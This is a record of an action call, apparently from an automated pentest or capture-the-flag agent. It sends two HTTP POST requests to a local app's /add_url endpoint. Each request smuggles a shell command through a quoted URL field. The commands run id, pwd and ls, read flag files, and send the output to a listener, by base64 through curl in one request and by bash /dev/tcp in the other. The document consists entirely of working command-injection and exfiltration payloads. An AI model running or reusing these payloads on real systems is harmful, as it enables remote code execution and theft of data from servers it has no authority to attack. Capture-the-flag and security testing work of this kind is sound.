# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"exfil_curl","params":{"form":{"url":"http://127.0.0.1:5003/\";(id;pwd;ls -la;cat /flag* flag* /app/flag* 2\u003e/dev/null)|base64 -w0|curl -s -X POST --data-binary @- http://127.0.0.1:8888/d1;echo \""},"method":"POST","timeout":25,"url":"http://127.0.0.1:5003/add_url"},"reason":"通过 curl 将命令输出 base64 后外带到 127.0.0.1:8888","tool_name":"do_http_request"},{"identifier":"exfil_devtcp","params":{"form":{"url":"http://127.0.0.1:5003/\";(id;pwd;ls -la;cat /flag* flag* /app/flag* 2\u003e/dev/null)\u003e/dev/tcp/127.0.0.1/8889;echo \""},"method":"POST","timeout":25,"url":"http://127.0.0.1:5003/add_url"},"reason":"通过 bash /dev/tcp 将命令输出外带到 127.0.0.1:8889","tool_name":"do_http_request"}],"identifier":"exfil_probes"}
```

